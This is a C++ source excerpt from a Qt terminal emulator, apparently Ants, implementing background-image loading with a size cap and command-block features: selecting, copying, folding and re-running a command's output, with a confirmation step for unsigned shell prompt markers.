void TerminalWidget::setBackgroundImage(const QString &path) {
    m_backgroundImagePath = path;
    if (path.isEmpty()) {
        m_backgroundImage = QImage();
    } else {
        // ANTS-1169: peek dimensions via QImageReader before
        // QImage(path) so a 50000×50000 PNG (or compression bomb)
        // can't trigger a multi-GB allocation at startup. Match the
        // MAX_IMAGE_DIM=4096 cap that Sixel / Kitty / iTerm2 image
        // intake already enforces in TerminalGrid.
        QImageReader reader(path);
        const QSize declared = reader.size();
        if (declared.width()  > TerminalGrid::MAX_IMAGE_DIM ||
            declared.height() > TerminalGrid::MAX_IMAGE_DIM) {
            m_backgroundImage = QImage();
        } else {
            m_backgroundImage = QImage(path);
            if (!m_backgroundImage.isNull())
                m_backgroundImage = m_backgroundImage.scaled(size(), Qt::KeepAspectRatioByExpanding,
                                                              Qt::SmoothTransformation);
        }
    }
    update();
}

// --- Semantic Output Selection ---

void TerminalWidget::selectCommandOutput(int globalLine) {
    const int index = promptRegionIndexAtLine(globalLine);
    if (index < 0) return;
    const auto [outFirst, outEnd] = m_grid->promptRegionOutputLines(index);
    if (outFirst >= outEnd) return;

    m_hasSelection = true;
    m_selStart = CellPos{outFirst, 0};
    m_selEnd = CellPos{outEnd - 1, m_grid->cols() - 1};
    update();
    copySelection();   // auto-copy to clipboard
}

// --- Command-block helpers (0.7.0) ---
//
// Block = one PromptRegion. Range = [startLine, nextRegion.startLine) (or end
// of grid for the last region). Inside a block:
//   prompt line   : region.startLine ... region.endLine
//   command text  : region.commandText
//   output text   : TerminalGrid::promptRegionOutputLines

int TerminalWidget::promptRegionIndexAtLine(int globalLine) const {
    const auto &regions = m_grid->promptRegions();
    if (regions.empty()) return -1;
    int gridEnd = m_grid->scrollbackSize() + m_grid->rows();
    for (size_t i = 0; i < regions.size(); ++i) {
        int start = regions[i].startLine;
        int end = (i + 1 < regions.size()) ? regions[i + 1].startLine : gridEnd;
        if (globalLine >= start && globalLine < end) return static_cast<int>(i);
    }
    return -1;
}

QString TerminalWidget::commandTextAt(int index) const {
    const auto &regions = m_grid->promptRegions();
    if (index < 0 || index >= static_cast<int>(regions.size())) return {};
    return regions[index].commandText;
}

QString TerminalWidget::outputTextAt(int index) const {
    const auto &regions = m_grid->promptRegions();
    if (index < 0 || index >= static_cast<int>(regions.size())) return {};
    const PromptRegion &pr = regions[index];
    if (!pr.hasOutput) return {};

    const auto [outStart, outEnd] = m_grid->promptRegionOutputLines(index);
    if (outStart >= outEnd) return {};

    QString text;
    for (int gl = outStart; gl < outEnd; ++gl) {
        QString line = lineText(gl);
        // A row that goes on in the next one is part of the same line.
        const bool goesOn = gl + 1 < outEnd && rowWrapped(gl);
        if (!goesOn) {
            chopTrailingWhitespace(line);
            line += '\n';
        }
        text += line;
    }
    return text;
}

std::optional<CommandBlock> TerminalWidget::commandBlock(quint64 id) const {
    const int index = m_grid->promptRegionIndexById(id);
    if (index < 0) return std::nullopt;
    const PromptRegion &pr = m_grid->promptRegions()[index];
    return CommandBlock{commandTextAt(index), outputTextAt(index),
                        exitStatusShown(pr) ? std::optional(pr.exitCode) : std::nullopt};
}

void TerminalWidget::rerunCommandAt(int index) {
    QString cmd = commandTextAt(index);
    if (cmd.isEmpty() || !hasPty()) return;
    // Write the command followed by carriage return (Enter). pasteToTerminal
    // is not used here: it would wrap the text in bracketed-paste markers and
    // apply the paste-risk prompt, while the trust check here is the signed
    // OSC 133 marker below.
    const QByteArray bytes = cmd.toUtf8();
    // ANTS-5029 — only signed OSC 133 markers prove this block came from the
    // shell; program output can print unsigned ones. So an unsigned re-run
    // shows the exact command first and writes it only when accepted.
    // ANTS-6107 — so does one over several lines, whose text may also hold
    // the shell's own continuation prompts, such as "> ".
    // ANTS-8037 — so does one whose text this tab's shell did not send: a
    // recorded session printed here again carries valid markers, and a command
    // read off the screen may include text that was there before the prompt.
    const bool isEnforced = m_grid->osc133HmacEnforced();
    const bool isSigned = isEnforced && m_grid->promptRegions()[index].fromTabShell;
    if (isSigned && !cmd.contains('\n')) {
        ptyWrite(bytes);
        ptyWrite(QByteArray("\r"));
        return;
    }
    QPointer<TerminalWidget> self(this);
    showSendConfirmation(
        QStringLiteral("confirmRerunDialog"), QStringLiteral("Re-run command"),
        QStringLiteral("<b>Run this command again?</b><br>")
            + (isSigned
                   ? QStringLiteral("It covers several lines, and may include "
                                    "prompt marks your shell added.")
               : isEnforced
                   ? QStringLiteral("Ants cannot confirm this is exactly what you typed "
                                    "in this tab, so check it first.")
                   : QStringLiteral("Ants cannot confirm it came from your shell, "
                                    "because prompt signing is not set up.")),
        cmd, QStringLiteral("&Run"),
        [self, bytes]() {
            if (!self) return;
            self->ptyWrite(bytes);
            self->ptyWrite(QByteArray("\r"));
        });
}

void TerminalWidget::toggleFoldAt(int index) {
    auto &regions = m_grid->promptRegions();
    if (index < 0 || index >= static_cast<int>(regions.size())) return;
    if (!canFold(regions, static_cast<std::size_t>(index))) return;
    // ANTS-7893 — preserve the prompt's row unless following live output.
    stopSmoothScroll();
    const int prompt = regions[index].startLine;
    const int row = currentView().rowOf(prompt);
    m_grid->toggleRegionFold(index);
    m_damageFolded = screenHasFoldedRows();
    if (m_scrollOffset && row >= 0) {
        const auto view = currentView();
        m_scrollOffset = view.offsetAt(view.positionOf(prompt) - row);
    }
    updateScrollBar();
    update();
}

void TerminalWidget::revealLine(int line) {
    if (m_grid->foldedRegions().empty()) return;
    const int i = promptRegionIndexAtLine(line);
    if (i < 0 || !m_grid->promptRegions()[i].folded) return;
    const auto [first, end] = m_grid->promptRegionOutputLines(i);
    if (line >= first && line < end) toggleFoldAt(i);
}

// "Last completed command" action: walk promptRegions backwards for the most
// recent region with commandEndMs > 0 && hasOutput. The walk skips the tail
// region when a command is still running so Ctrl+Alt+O never copies partial
// output. Returns characters copied, or -1 when no completed command exists
// (fresh terminal, no shell-integration markers, or a single in-progress
// command). We intentionally don't fall back to lastCommandOutput() — that
// helper caps at 100 lines for commandFailed trigger noise, and a user
// asking to copy expects the full output or a clear "nothing to copy"
// signal, not a silently truncated string.
int TerminalWidget::copyLastCommandOutput() {
    const auto &regions = m_grid->promptRegions();
    for (int i = static_cast<int>(regions.size()) - 1; i >= 0; --i) {
        const PromptRegion &pr = regions[i];
        if (pr.commandEndMs > 0 && pr.hasOutput) {
            QString text = outputTextAt(i);
            if (text.isEmpty()) return -1;
            clipboardguard::writeText(text,
                clipboardguard::Source::Trusted);
            return text.size();
        }
    }
    return -1;
}

// "Re-run last completed command" action: same tail-skip rule as
// copyLastCommandOutput. Returns the re-run region index, or -1 if no
// finished command exists. It does not check what the shell is doing now,
// and returns the index even when the re-run confirmation is then
// cancelled (ANTS-5830).
int TerminalWidget::rerunLastCommand() {
    const auto &regions = m_grid->promptRegions();
    for (int i = static_cast<int>(regions.size()) - 1; i >= 0; --i) {
        if (regions[i].commandEndMs > 0) {
            rerunCommandAt(i);
            return i;
        }
    }
    return -1;
}

